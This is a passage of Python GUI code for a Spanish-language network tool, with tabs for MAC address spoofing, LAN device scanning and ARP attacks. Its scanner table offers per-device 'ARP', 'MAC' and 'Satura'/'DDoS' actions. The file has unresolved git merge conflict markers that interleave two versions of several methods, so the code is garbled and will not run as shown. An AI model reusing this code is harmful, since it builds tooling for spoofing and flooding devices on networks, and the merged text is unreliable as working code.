            def _query():
                real_mac = self.mac_module._get_current_mac_powershell(iface_name)
                if real_mac:
                    formatted = self.mac_module.format_mac_colons(real_mac)
                    self.root.after(0, lambda: self.mac_lbl_actual.configure(text=formatted) if self.mac_lbl_actual else None)
            threading.Thread(target=_query, daemon=True).start()

    def _mac_auto_detect(self):
        """Detección silenciosa inicial de adaptadores en segundo plano."""
        def _task():
            ifaces = self.mac_module.find_interfaces()
            if ifaces:
                self._mac_ifaces_cache = ifaces
                names = [i['name'] for i in ifaces if i.get('name')]
                def _update_ui():
                    if hasattr(self, 'mac_iface') and isinstance(self.mac_iface, ctk.CTkComboBox):
                        self.mac_iface.configure(values=names)
                        cur = self.mac_iface.get()
                        if cur not in names and names:
                            self.mac_iface.set(names[0])
                            self._mac_on_adapter_selected(names[0])
                        elif cur in names:
                            self._mac_on_adapter_selected(cur)
                try:
                    self.root.after(0, _update_ui)
                except Exception:
                    pass
        threading.Thread(target=_task, daemon=True).start()

    def _mac_aplicar(self):
        iface = self.mac_iface.get().strip() if self.mac_iface else ""
        oui   = self.mac_oui.get().lower() if self.mac_oui else "aleatorio"
        nueva = ((self.mac_nueva.get().strip() if self.mac_nueva else "") or
                 self.mac_module.generate_random_mac(oui if oui != "aleatorio" else None)).upper()
        self.mac_out.delete("1.0", "end")

        def _task():
            exito = self.mac_module.apply_mac_change(iface, nueva, lambda txt: self._write(self.mac_out, txt))
            # Refrescar adaptadores tras el cambio
            time.sleep(1)
            self._mac_auto_detect()

        threading.Thread(target=_task, daemon=True).start()

    def _mac_restaurar(self):
        iface = self.mac_iface.get().strip() if self.mac_iface else ""
        self.mac_out.delete("1.0", "end")

        def _task():
            self.mac_module.restore_mac(iface, lambda txt: self._write(self.mac_out, txt))
            time.sleep(1)
            self._mac_auto_detect()

        threading.Thread(target=_task, daemon=True).start()

    def _mac_listar(self):
        self.mac_out.delete("1.0", "end")
        self._write(self.mac_out, "» Detectando adaptadores de red de Windows...\n")
        self._write(self.mac_out, "─"*52 + "\n")

        def _task():
            ifaces = self.mac_module.find_interfaces(write_callback=lambda txt: self._write(self.mac_out, txt))
            self._write(self.mac_out, "─"*52 + "\n")
            if ifaces:
                self._mac_ifaces_cache = ifaces
                names = [i['name'] for i in ifaces if i.get('name')]
                self._write(self.mac_out, f"✓ {len(ifaces)} adaptadores detectados. Selecciona uno en el desplegable superior.\n")
                def _update_ui():
                    if hasattr(self, 'mac_iface') and isinstance(self.mac_iface, ctk.CTkComboBox):
                        self.mac_iface.configure(values=names)
                        if names and self.mac_iface.get() not in names:
                            self.mac_iface.set(names[0])
                        self._mac_on_adapter_selected(self.mac_iface.get())
                try:
                    self.root.after(0, _update_ui)
                except Exception:
                    pass
            else:
                self._write(self.mac_out, "[!] No se detectaron adaptadores activos.\n")

        threading.Thread(target=_task, daemon=True).start()

    # ── ESCÁNER ───────────────────────────────────────────────────────────────
    _SCAN_COLS = [
        (0, "SO",              96, 0, "center"),
        (1, "IP",             128, 0, "center"),
        (2, "MAC / Fab.",     154, 1, "w"),
        (3, "Hostname",       148, 2, "w"),
        (4, "Etiqueta",       134, 1, "center"),
        (5, "Rol",             90, 0, "center"),
        (6, "ARP",             50, 0, "center"),
        (7, "MAC",             50, 0, "center"),
        (8, "Satura",          60, 0, "center"),
        (9, "Acción",         104, 0, "center"),
    ]

    def _apply_scan_grid(self, frame):
        """Aplica la misma configuración de columnas a cabecera y filas del Escáner."""
        for col_idx, _title, min_w, weight, _anchor in self._SCAN_COLS:
            frame.columnconfigure(col_idx, minsize=min_w, weight=weight)

    def _build_scanner(self, p):
        """Construye la pestaña Escáner con diseño limpio, tipografía amplia y tabla alineada."""
        _pad(p, 4)

        # 1. Header Box con estilo Unificado
        _make_header_box(p, "Escáner LAN — Descubrimiento Inteligente de Dispositivos",
                         "ARP activo + mDNS + DHCP pasivo", icon="🌐")

        # 2. Fila de controles: rango, timeout, botones en tarjeta limpia
        ctrl_card = _make_card(p)

        ctrl_inner = ctk.CTkFrame(ctrl_card, fg_color="transparent")
        ctrl_inner.pack(fill="x", padx=8, pady=4)

        ctk.CTkLabel(ctrl_inner, text="Rango:", font=get_font("Segoe UI", 12, "bold"),
                     text_color=THEME["text_secondary"]).pack(side="left", padx=(4, 6))
        rango_def = self.scanner_module.get_default_range()
        self.scan_rango = ctk.CTkEntry(
            ctrl_inner, width=235, height=34, fg_color=THEME["bg_input"],
            border_color=THEME["border"], font=get_font("Consolas", 12),
            placeholder_text="192.168.1.0/24, 192.168.2.0/24"
        )
        self.scan_rango.insert(0, rango_def)
        self.scan_rango.pack(side="left", padx=(0, 6))

        self._btn(ctrl_inner, "🔄", self._scan_refresh_range,
                  THEME["slate_btn"], width=34, height=34, corner_radius=6
        ).pack(side="left", padx=(0, 10))

        ctk.CTkLabel(ctrl_inner, text="Timeout (s):", font=get_font("Segoe UI", 12, "bold"),
                     text_color=THEME["text_secondary"]).pack(side="left", padx=(0, 6))
        self.scan_timeout = ctk.CTkEntry(
            ctrl_inner, width=54, height=34, fg_color=THEME["bg_input"],
            border_color=THEME["border"], font=get_font("Consolas", 12)
        )
        self.scan_timeout.insert(0, "3")
        self.scan_timeout.pack(side="left", padx=(0, 12))

        self.scan_btn = self._btn(ctrl_inner, "🔍 Escanear Red", self._scan_start,
                                   THEME["green"], width=155, height=34, corner_radius=6,
                                   font=get_font("Segoe UI", 12, "bold"))
        self.scan_btn.pack(side="left", padx=(0, 8))

        self._btn(ctrl_inner, "💾 Guardar en BD", self._scan_guardar_bd,
                  THEME["blue"], width=145, height=34, corner_radius=6,
                  font=get_font("Segoe UI", 12, "bold")).pack(side="left", padx=(0, 4))

        # 3. Barra de filtro en tiempo real en tarjeta estilizada
        filter_card = _make_card(p)

        filt_inner = ctk.CTkFrame(filter_card, fg_color="transparent")
        filt_inner.pack(fill="x", padx=8, pady=3)

        ctk.CTkLabel(filt_inner, text="🔎 Filtrar:",
                     font=get_font("Segoe UI", 12, "bold"),
                     text_color=THEME["text_cyan"]).pack(side="left", padx=(4, 8))
        self.scan_filter_var = ctk.StringVar()
        self.scan_filter_var.trace_add("write", lambda *_: self._scan_apply_filter())
        filt_entry = ctk.CTkEntry(filt_inner, textvariable=self.scan_filter_var,
                                   width=360, height=32, fg_color=THEME["bg_input"],
                                   border_color=THEME["border"], font=get_font("Segoe UI", 12),
                                   placeholder_text="Filtrar por IP, MAC, fabricante, hostname, etiqueta...")
        filt_entry.pack(side="left", padx=(0, 6))

        self._btn(filt_inner, "✕", lambda: self.scan_filter_var.set(""),
                  THEME["slate_btn"], width=32, height=32, corner_radius=6,
                  font=get_font("Segoe UI", 11, "bold")).pack(side="left", padx=(0, 14))

        self._scan_lbl_count = ctk.CTkLabel(filt_inner, text="",
                                             font=get_font("Segoe UI", 12, "bold"),
                                             text_color=THEME["text_green"])
        self._scan_lbl_count.pack(side="left")

        # 4. Cabecera de la tabla con alineación milimétrica mediante grid
        self._scan_hdr_frame = ctk.CTkFrame(
            p, fg_color=THEME["bg_header"], corner_radius=6,
            border_width=1, border_color=THEME["border"]
        )
        self._scan_hdr_frame.pack(fill="x", pady=(0, 2), padx=(4, 20))
        self._apply_scan_grid(self._scan_hdr_frame)

        for col_idx, txt, _min_w, _wt, anchor in self._SCAN_COLS:
            ctk.CTkLabel(
                self._scan_hdr_frame, text=txt, anchor=anchor,
                font=get_font("Segoe UI", 12, "bold"),
                text_color=THEME["text_secondary"]
            ).grid(row=0, column=col_idx, sticky="ew", padx=5, pady=7)

        # 5. Contenedor scrollable de resultados
        self.scan_results_frame = ctk.CTkScrollableFrame(
            p, fg_color=THEME["bg_term"], corner_radius=6,
            border_width=1, border_color=THEME["border"],
            scrollbar_button_color="#18202f",
            scrollbar_button_hover_color="#243046",
        )
        self.scan_results_frame.pack(fill="both", expand=True, padx=2, pady=(0, 2))
        self._scan_render_empty()

    def _scan_render_empty(self):
        """Muestra un mensaje limpio cuando aún no hay resultados o el filtro no coincide."""
        if not self.scan_results_frame:
            return
        for w in self.scan_results_frame.winfo_children():
            w.destroy()

        has_data = bool(self._scan_results_data)
        icon_txt = "🔎" if has_data else "🌐"
        title_txt = "Sin coincidencias para el filtro actual" if has_data else "Pulsa «🔍 Escanear Red» para descubrir dispositivos"
        sub_txt = (
            "Prueba con otra IP, MAC, fabricante o limpia el cuadro de búsqueda."
            if has_data else
            "Se mostrará cada equipo con su sistema operativo, IP, MAC, fabricante, hostname y acciones rápidas."
        )

        wrap = ctk.CTkFrame(self.scan_results_frame, fg_color="transparent")
        wrap.pack(fill="x", padx=24, pady=48)
        ctk.CTkLabel(wrap, text=icon_txt, font=get_font("Segoe UI", 26)).pack(pady=(4, 6))
        ctk.CTkLabel(
            wrap, text=title_txt,
            font=get_font("Segoe UI", 14, "bold"),
            text_color=THEME["text_primary"]
        ).pack(pady=(0, 4))
        ctk.CTkLabel(
            wrap, text=sub_txt,
            font=get_font("Segoe UI", 11),
            text_color=THEME["text_secondary"]
        ).pack()

    def _scan_refresh_range(self):
        """Actualiza dinámicamente la configuración y el rango de la red activa (Wi-Fi o Ethernet)."""
        rango_nuevo = self.scanner_module.get_default_range(force_refresh=True)
        if self.scan_rango:
            self.scan_rango.delete(0, "end")
            self.scan_rango.insert(0, rango_nuevo)
        gw = config.GATEWAY
        ip = config.IP_LOCAL
        mac = config.MAC
        if self._lbl_net_info:
            ready = (gw != "—" and ip != "127.0.0.1")
            self._lbl_net_info.configure(
                text=f"🌐 GW: {gw}   │   💻 IP: {ip}   │   🔌 MAC: {mac}",
                text_color=THEME["text_cyan"] if ready else THEME["text_muted"]
            )
        self._log(f"[RED] Red activa actualizada: {rango_nuevo} (GW: {gw}, IP: {ip})", "ok")
=======
        self.arp_out.delete("1.0", "end")
        self.arp_module.diagnosticar(
            objetivo,
            lambda txt: self._write(self.arp_out, txt),
        )

    def _arp_stop(self):
        self.arp_module.stop_attack(lambda txt: self._write(self.arp_out, txt))
        self.arp_start_btn.configure(state="normal", fg_color="#c62828")
        self.arp_stop_btn.configure(state="disabled", fg_color="#37474f")
        self._badge_set("arp", False)

    # ── MAC ──────────────────────────────────────────────────────────────────
    def _build_mac(self, p):
        """Construye la pestaña MAC."""
        _pad(p)
        ctk.CTkLabel(p, text="MAC Spoofing — Cambio de identidad de red",
                     font=ctk.CTkFont(size=13, weight="bold"),
                     text_color="#546e7a").pack(anchor="w", padx=4, pady=(0, 6))

        self.mac_iface = _campo(p, "Interfaz:", valor="Ethernet" if os.name == "nt" else "eth0")
        self.mac_nueva = _campo(p, "Nueva MAC (manual/gen.):", placeholder="AA:BB:CC:DD:EE:FF")

        oui_row = ctk.CTkFrame(p, fg_color="transparent")
        oui_row.pack(fill="x", pady=3)
        ctk.CTkLabel(oui_row, text="Generar MAC (Ejemplos):", width=170, anchor="w",
                     font=ctk.CTkFont(size=12)).pack(side="left")
        self.mac_oui = ctk.StringVar(value="Aleatorio")
        ctk.CTkOptionMenu(oui_row, values=["Aleatorio", "Apple", "Samsung", "Genérico"],
                          variable=self.mac_oui, width=130,
                          fg_color="#1a1a1a", button_color="#1565c0",
                          font=ctk.CTkFont(size=12)).pack(side="left")

        def _generar_mac():
            oui = self.mac_oui.get().lower()
            nueva = self.mac_module.generate_random_mac(oui if oui != "aleatorio" else None)
            self.mac_nueva.delete(0, "end")
            self.mac_nueva.insert(0, nueva.upper())

        self._btn(oui_row, "Generar", _generar_mac, "#2e7d32", width=70).pack(side="left", padx=10)

        bf = _btn_row(p)
        self._btn(bf, "Aplicar MAC",         self._mac_aplicar,  "#e65100").pack(side="left", padx=(0, 10))
        self._btn(bf, "📋 Listar Interfaces", self._mac_listar,  "#1565c0").pack(side="left", padx=(0, 10))
        self._btn(bf, "MAC propia",
                  lambda: self._log(f"[MAC] Original: {MAC}", "info"), "#37474f").pack(side="left")

        _sep(p)
        self.mac_out = _out(p, 10)

    def _mac_aplicar(self):
        iface = self.mac_iface.get().strip()
        oui   = self.mac_oui.get().lower()
        nueva = (self.mac_nueva.get().strip() or
                 self.mac_module.generate_random_mac(oui if oui != "aleatorio" else None)).upper()
        self.mac_out.delete("1.0", "end")
        self.mac_module.apply_mac_change(iface, nueva, lambda txt: self._write(self.mac_out, txt))

    def _mac_listar(self):
        self.mac_out.delete("1.0", "end")
        self._write(self.mac_out, "» Escaneando interfaces de red (ipconfig /all)...\n")
        self._write(self.mac_out, "─"*48 + "\n")
        self.mac_module.find_interfaces(write_callback=lambda txt: self._write(self.mac_out, txt))
        self._write(self.mac_out, "─"*48 + "\n")
        self._write(self.mac_out, "✓ Usa el nombre exacto de la interfaz en el campo superior.\n")

    # ── ESCÁNER ───────────────────────────────────────────────────────────────
    def _build_scanner(self, p):
        """Construye la pestaña Escáner con tabla interactiva de resultados."""
        _pad(p, 4)
        ctk.CTkLabel(p, text="Escáner LAN — Descubrimiento de dispositivos",
                     font=ctk.CTkFont(size=14, weight="bold"),
                     text_color="#4fc3f7").pack(anchor="w", padx=4, pady=(0, 6))

        # Fila de controles: rango, timeout, botones
        ctrl_row = ctk.CTkFrame(p, fg_color="transparent")
        ctrl_row.pack(fill="x", pady=(0, 6))

        ctk.CTkLabel(ctrl_row, text="Rango:", width=50, anchor="w",
                     font=ctk.CTkFont(size=13)).pack(side="left")
        rango_def = self.scanner_module.get_default_range()
        self.scan_rango = ctk.CTkEntry(ctrl_row, width=170, fg_color="#111111",
                                        border_color="#2a2a2a",
                                        font=ctk.CTkFont(size=13))
        self.scan_rango.insert(0, rango_def)
        self.scan_rango.pack(side="left", padx=(0, 10))

        ctk.CTkLabel(ctrl_row, text="Timeout:", width=65, anchor="w",
                     font=ctk.CTkFont(size=13)).pack(side="left")
        self.scan_timeout = ctk.CTkEntry(ctrl_row, width=50, fg_color="#111111",
                                          border_color="#2a2a2a",
                                          font=ctk.CTkFont(size=13))
        self.scan_timeout.insert(0, "3")
        self.scan_timeout.pack(side="left", padx=(0, 12))

        self.scan_btn = self._btn(ctrl_row, "🔍 Escanear", self._scan_start,
                                   "#00695c", width=130, height=36)
        self.scan_btn.pack(side="left", padx=(0, 6))

        self._btn(ctrl_row, "💾 Guardar en BD", self._scan_guardar_bd,
                  "#1565c0", width=140, height=36).pack(side="left", padx=(0, 4))

        # Barra de filtro en tiempo real
        filter_row = ctk.CTkFrame(p, fg_color="#0d0d0d", corner_radius=6)
        filter_row.pack(fill="x", pady=(0, 6), ipady=4)
        ctk.CTkLabel(filter_row, text=" 🔎 Buscar:",
                     font=ctk.CTkFont(size=13, weight="bold"),
                     text_color="#90a4ae", width=85, anchor="w").pack(side="left", padx=(6, 0))
        self.scan_filter_var = ctk.StringVar()
        self.scan_filter_var.trace_add("write", lambda *_: self._scan_apply_filter())
        filt_entry = ctk.CTkEntry(filter_row, textvariable=self.scan_filter_var,
                                   width=300, fg_color="#141414",
                                   border_color="#333333",
                                   font=ctk.CTkFont(size=13),
                                   placeholder_text="Escribe para filtrar: IP, MAC, hostname, alias...")
        filt_entry.pack(side="left", padx=(0, 12))

        self._scan_lbl_count = ctk.CTkLabel(filter_row, text="",
                                             font=ctk.CTkFont(size=12, weight="bold"),
                                             text_color="#69f0ae")
        self._scan_lbl_count.pack(side="left")

        # Cabecera de la tabla (columnas centradas y con mayor separación)
        self._scan_hdr_frame = ctk.CTkFrame(p, fg_color="#141418", corner_radius=5)
        self._scan_hdr_frame.pack(fill="x", pady=(2, 0))
        for txt, w in [("SO", 55), ("IP", 105), ("MAC", 130), ("Hostname", 110),
                       ("Etiqueta", 140), ("Rol", 65),
                       ("ARP", 40), ("MAC", 40), ("DDoS", 44), ("Acción", 120)]:
            ctk.CTkLabel(self._scan_hdr_frame, text=txt, width=w, anchor="center",
                         font=ctk.CTkFont(size=12, weight="bold"),
                         text_color="#78909c").pack(side="left", padx=3, pady=5)

        # Contenedor scrollable de resultados
        self.scan_results_frame = ctk.CTkScrollableFrame(
            p, fg_color="#0a0a0a", corner_radius=0,
            scrollbar_button_color="#252525",
            scrollbar_button_hover_color="#333333",
        )
        self.scan_results_frame.pack(fill="both", expand=True, pady=(0, 0))
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

    def _scan_start(self):
        if not SCAPY_OK:
            self._npcap_warn()
            return

        rango = self.scan_rango.get().strip()
<<<<<<< HEAD
        if not rango or rango in ("—", ""):
            rango = self.scanner_module.get_default_range(force_refresh=True)
            self.scan_rango.delete(0, "end")
            self.scan_rango.insert(0, rango)
=======
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        try:
            timeout = int(self.scan_timeout.get())
        except ValueError:
            timeout = 3

        self.scan_btn.configure(state="disabled", text="Escaneando…")
        # Mantener los dispositivos previos visibles en pantalla mientras se escanea
        if self._scan_results_data:
            self._scan_lbl_count.configure(
                text=f"🔄 Escaneando... ({len(self._scan_results_data)} anteriores en pantalla)",
<<<<<<< HEAD
                text_color=THEME["text_amber"]
            )
        else:
            self._scan_lbl_count.configure(text="🔄 Escaneando red...", text_color=THEME["text_amber"])
=======
                text_color="#ffb74d"
            )
        else:
            self._scan_lbl_count.configure(text="🔄 Escaneando red...", text_color="#ffb74d")
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

        self.scanner_module.scan_network(
            rango, timeout,
            write_callback   = lambda txt: None,
<<<<<<< HEAD
            stop_callback    = lambda: self.scan_btn.configure(state="normal", text="🔍 Escanear Red"),
=======
            stop_callback    = lambda: self.scan_btn.configure(state="normal", text="🔍 Escanear"),
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            result_callback  = lambda results: self.root.after(0, lambda r=results: self._scan_populate(r))
        )

    def _scan_populate(self, results: list):
        """Construye las filas interactivas de la tabla de resultados del escáner.

        Re-escaneo incremental: conserva los dispositivos escaneados anteriormente,
        incorpora los dispositivos nuevos y elimina automáticamente los que ya no responden.
        """
        results = sorted(results, key=lambda x: ipaddress.ip_address(x["ip"]))
        results = enriquecer_resultados(results)

        if self._scan_results_data:
            # Mapa de dispositivos del escaneo anterior
            prev_by_mac = {item.get("mac", "").lower(): item for item in self._scan_results_data}
            current_macs = {item.get("mac", "").lower() for item in results}

            num_nuevos = sum(1 for m in current_macs if m not in prev_by_mac)
            num_eliminados = sum(1 for m in prev_by_mac if m not in current_macs)

            merged = []
            for item in results:
                mac_key = item.get("mac", "").lower()
                if mac_key in prev_by_mac:
                    # Dispositivo ya existía: conservar alias, notas y hostname previo si aplica
                    prev = prev_by_mac[mac_key]
                    if prev.get("alias") and not item.get("alias"):
                        item["alias"] = prev["alias"]
                    if prev.get("notas") and not item.get("notas"):
                        item["notas"] = prev["notas"]
<<<<<<< HEAD
                    if prev.get("hostname") and prev["hostname"] not in ("Desconocido", "—", "") and (not item.get("hostname") or item.get("hostname") in ("Desconocido", "—", "")):
                        # Asegurar que no arrastramos un alias antiguo que se hubiera colado como hostname y que sea válido
                        if prev["hostname"] != prev.get("alias") and _es_hostname_valido(prev["hostname"], item.get("ip")):
                            item["hostname"] = prev["hostname"]
=======
                    if prev.get("hostname") and not item.get("hostname"):
                        item["hostname"] = prev["hostname"]
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
                    if prev.get("known"):
                        item["known"] = True
                    item["es_nuevo"] = False
                else:
                    item["es_nuevo"] = True
                merged.append(item)

            self._scan_results_data = merged

            # Detalles claros del re-escaneo
            detalles = []
            if num_nuevos > 0:
                detalles.append(f"+{num_nuevos} nuevo{'s' if num_nuevos > 1 else ''}")
            if num_eliminados > 0:
                detalles.append(f"-{num_eliminados} desconectado{'s' if num_eliminados > 1 else ''}")

            if detalles:
                info_txt = f"{len(merged)} activos ({', '.join(detalles)})"
            else:
                info_txt = f"{len(merged)} activos (sin cambios)"

<<<<<<< HEAD
            self._scan_lbl_count.configure(text=info_txt, text_color=THEME["text_green"])
=======
            self._scan_lbl_count.configure(text=info_txt, text_color="#69f0ae")
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            self._log(f"[SCAN] Actualizado: {info_txt}", "ok")
        else:
            for item in results:
                item["es_nuevo"] = False
            self._scan_results_data = results
<<<<<<< HEAD
            self._scan_lbl_count.configure(text=f"{len(results)} dispositivos encontrados", text_color=THEME["text_green"])
=======
            self._scan_lbl_count.configure(text=f"{len(results)} dispositivos encontrados", text_color="#69f0ae")
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            self._log(f"[SCAN] Fin: {len(results)} dispositivos encontrados.", "ok")

        self._scan_render(self._scan_results_data)

    def _scan_apply_filter(self):
        """Aplica el filtro de búsqueda en tiempo real sobre los resultados."""
        filtro = self.scan_filter_var.get().strip().lower()
        if not filtro:
            self._scan_render(self._scan_results_data)
            return

        filtered = []
        for item in self._scan_results_data:
<<<<<<< HEAD
            # Buscar en IP, MAC, hostname, alias, SO, fabricante, rol
=======
            # Buscar en IP, MAC, hostname, alias, SO, rol
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            haystack = " ".join([
                item.get("ip", ""),
                item.get("mac", ""),
                item.get("hostname", ""),
                item.get("alias", ""),
                item.get("os", ""),
<<<<<<< HEAD
                item.get("fabricante", ""),
=======
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
                item.get("rol", ""),
            ]).lower()
            if filtro in haystack:
                filtered.append(item)
        self._scan_render(filtered)

    def _scan_render(self, results: list):
<<<<<<< HEAD
        """Renderiza las filas de resultados en la tabla con altura uniforme y texto amplio y vistoso."""
=======
        """Renderiza las filas de resultados en la tabla."""
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
        for w in self.scan_results_frame.winfo_children():
            w.destroy()

        total = len(self._scan_results_data)
        shown = len(results)
        if total > 0:
            txt = f"{shown}/{total} dispositivos" if shown != total else f"{total} dispositivos encontrados"
<<<<<<< HEAD
            self._scan_lbl_count.configure(text=txt, text_color=THEME["text_green"])
        else:
            self._scan_lbl_count.configure(text="")

        if not results:
            self._scan_render_empty()
            return

        # ── Altura fija por fila (más amplia para mayor visibilidad) ───────────
        ROW_H = 46

        # ── Paleta viva y clara de SO: (icono, etiqueta_corta, color) ─────────
        so_estilos = {
            "Windows":                    ("🪟", "Windows", "#64b5f6"),
            "PC":                         ("💻", "PC",      "#64b5f6"),
            "Linux":                      ("🐧", "Linux",   "#81c784"),
            "Raspberry Pi (Linux)":       ("🍓", "RasPi",   "#f87171"),
            "Mac":                        ("🍎", "macOS",   "#ce93d8"),
            "macOS":                      ("🍎", "macOS",   "#ce93d8"),
            "iOS":                        ("📱", "iOS",     "#f472b6"),
            "iPhone (iOS)":               ("📱", "iPhone",  "#f472b6"),
            "iPad (iPadOS)":              ("📱", "iPad",    "#f472b6"),
            "iOS (iPad)":                 ("📱", "iPad",    "#f472b6"),
            "iOS (iPhone)":               ("📱", "iPhone",  "#f472b6"),
            "Android":                    ("🤖", "Android", "#a3e635"),
            "Móvil / Tablet":             ("📱", "Móvil",   "#f472b6"),
            "iOS / Android":              ("📱", "Móvil",   "#f472b6"),
            "Amazon Echo":                ("🔊", "Echo",    "#38bdf8"),
            "Amazon Echo / Fire TV":      ("🔊", "Echo",    "#38bdf8"),
            "Alexa":                      ("🔊", "Alexa",   "#38bdf8"),
            "PlayStation 5":              ("🎮", "PS5",     "#b388ff"),
            "PlayStation 4":              ("🎮", "PS4",     "#b388ff"),
            "PlayStation":                ("🎮", "PS",      "#b388ff"),
            "Nintendo Switch":            ("🎮", "Switch",  "#fb7185"),
            "Nintendo":                   ("🎮", "Nint.",   "#fb7185"),
            "Smart TV":                   ("📺", "Smart TV","#fb923c"),
            "Google Cast":                ("📺", "Cast",    "#7dd3fc"),
            "Google Cast / Smart Device": ("📺", "Cast",    "#7dd3fc"),
            "Consola":                    ("🎮", "Consola", "#b388ff"),
            "IoT":                        ("🔌", "IoT",     "#fbbf24"),
            "IoT (embebido)":             ("🔌", "IoT",     "#fbbf24"),
            "Impresora":                  ("🖨️", "Impr.",   "#cbd5e1"),
            "Router":                     ("🌐", "Router",  "#fbbf24"),
            "Router / AP":                ("🌐", "Router",  "#fbbf24"),
            "Desconocido":                ("❓", "—",       "#64748b"),
        }

        # ── Helper: truncar texto con elipsis ─────────────────────────────────
        def _trunc(text: str, max_chars: int) -> str:
            """Devuelve texto truncado con '…' si supera max_chars."""
            if not text:
                return text
            return text if len(text) <= max_chars else text[:max_chars - 1] + "…"

        # ── Helper: tooltip sencillo con tk.Toplevel ──────────────────────────
        def _bind_tooltip(widget, full_text: str):
            """Muestra full_text en un pequeño tooltip flotante al pasar el cursor."""
            if not full_text:
                return
            tip_win = [None]

            def _show(event):
                if tip_win[0] or not full_text:
                    return
                tw = tk.Toplevel(widget)
                tw.wm_overrideredirect(True)
                tw.wm_attributes("-topmost", True)
                tw.configure(bg="#1e2535")
                lbl = tk.Label(
                    tw, text=full_text, background="#1e2535",
                    foreground="#cfd8dc", relief="flat",
                    font=("Consolas", 10), padx=6, pady=3
                )
                lbl.pack()
                x = event.x_root + 14
                y = event.y_root + 10
                tw.wm_geometry(f"+{x}+{y}")
                tip_win[0] = tw

            def _hide(_event=None):
                if tip_win[0]:
                    try:
                        tip_win[0].destroy()
                    except Exception:
                        pass
                    tip_win[0] = None

            widget.bind("<Enter>", _show, add="+")
            widget.bind("<Leave>", _hide, add="+")
            widget.bind("<ButtonPress>", _hide, add="+")
=======
            self._scan_lbl_count.configure(text=txt)
        else:
            self._scan_lbl_count.configure(text="")

        so_colores = {
            "Windows":     "#64b5f6",
            "Linux":       "#81c784",
            "Mac":         "#ce93d8",
            "Router":      "#ffb74d",
            "Desconocido": "#607d8b",
        }
        # Abreviar SO para ancho consistente
        so_corto = {
            "Desconocido": "N/D",
        }
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe

        for idx, item in enumerate(results):
            ip       = item["ip"]
            mac      = item["mac"]
            os_name  = item.get("os", "Desconocido")
<<<<<<< HEAD
            fab      = item.get("fabricante", "") or "Fabricante desconocido"
            hostname = item.get("hostname", "") or ""
            alias    = item.get("alias", "") or ""
            rol      = item["rol"]
            known    = item.get("known", False)
            es_nuevo = item.get("es_nuevo", False)

            # ── Contenedor de fila limpio y con altura uniforme (46px) ────────
            row = ctk.CTkFrame(
                self.scan_results_frame,
                fg_color=THEME["bg_card"] if idx % 2 == 0 else THEME["bg_card_inner"],
                corner_radius=6,
                border_width=1,
                border_color=THEME["border_subtle"],
                height=ROW_H,
            )
            row.pack(fill="x", pady=2, padx=2)
            row.grid_propagate(False)
            row.rowconfigure(0, weight=1)
            self._apply_scan_grid(row)

            # ── Col 0: SO (Icono + Nombre claro) ──────────────────────────────
            so_icon, so_short, so_color = so_estilos.get(
                os_name, ("💻", _trunc(os_name, 9), THEME["text_secondary"])
            )
            so_label = f"{so_icon} {so_short}" if so_short != "—" else "—"
            lbl_so = ctk.CTkLabel(
                row, text=so_label, anchor="center",
                font=get_font("Segoe UI", 12, "bold"),
                text_color=so_color
            )
            lbl_so.grid(row=0, column=0, sticky="ew", padx=4)
            _bind_tooltip(lbl_so, f"SO: {os_name}")

            # ── Col 1: Dirección IP (Grande y vistosa) ────────────────────────
            ip_txt = _trunc(ip, 16)
            lbl_ip = ctk.CTkLabel(
                row, text=ip_txt, anchor="center",
                font=get_font("Consolas", 13, "bold"),
                text_color=THEME["text_cyan"]
            )
            lbl_ip.grid(row=0, column=1, sticky="ew", padx=4)
            if ip != ip_txt:
                _bind_tooltip(lbl_ip, ip)

            # ── Col 2: MAC & Fabricante (2 líneas claras) ─────────────────────
            mac_box = ctk.CTkFrame(row, fg_color="transparent")
            mac_box.grid(row=0, column=2, sticky="ew", padx=5)
            lbl_mac = ctk.CTkLabel(
                mac_box, text=_trunc(mac, 18), anchor="w",
                font=get_font("Consolas", 12, "bold"),
                text_color=THEME["text_purple"]
            )
            lbl_mac.pack(anchor="w")
            fab_txt = _trunc(fab, 22)
            lbl_fab = ctk.CTkLabel(
                mac_box, text=fab_txt, anchor="w",
                font=get_font("Segoe UI", 10),
                text_color=THEME["text_secondary"]
            )
            lbl_fab.pack(anchor="w")
            if fab != fab_txt:
                _bind_tooltip(lbl_fab, fab)

            # ── Col 3: Hostname ───────────────────────────────────────────────
            if hostname and hostname not in ("Desconocido", "—", "") and _es_hostname_valido(hostname, ip):
                host_raw   = hostname
                host_color = THEME["text_cyan"]
                host_bold  = True
            else:
                host_raw   = "—"
                host_color = THEME["text_muted"]
                host_bold  = False
            host_txt = _trunc(host_raw, 22)
            lbl_host = ctk.CTkLabel(
                row, text=host_txt, anchor="w",
                font=get_font("Consolas", 12, "bold" if host_bold else "normal"),
                text_color=host_color
            )
            lbl_host.grid(row=0, column=3, sticky="ew", padx=5)
            if host_raw != host_txt and host_raw != "—":
                _bind_tooltip(lbl_host, host_raw)

            # ── Col 4: Etiqueta / Estado ──────────────────────────────────────
            if alias:
                alias_raw   = alias
                alias_color = THEME["text_amber"]
                alias_bold  = True
            elif es_nuevo:
                alias_raw   = "★ Nuevo"
                alias_color = THEME["text_green"]
                alias_bold  = True
            elif known:
                alias_raw   = "✓ Guardado"
                alias_color = THEME["text_green"]
                alias_bold  = False
            else:
                alias_raw   = "—"
                alias_color = THEME["text_muted"]
                alias_bold  = False
            alias_txt = _trunc(alias_raw, 18)
            lbl_alias = ctk.CTkLabel(
                row, text=alias_txt, anchor="center",
                font=get_font("Segoe UI", 12, "bold" if alias_bold else "normal"),
                text_color=alias_color
            )
            lbl_alias.grid(row=0, column=4, sticky="ew", padx=4)
            if alias_raw != alias_txt:
                _bind_tooltip(lbl_alias, alias_raw)

            # ── Col 5: Rol ────────────────────────────────────────────────────
            if "Gateway" in rol:
                rol_raw, rol_color, rol_bold = "★ Gateway", THEME["text_amber"], True
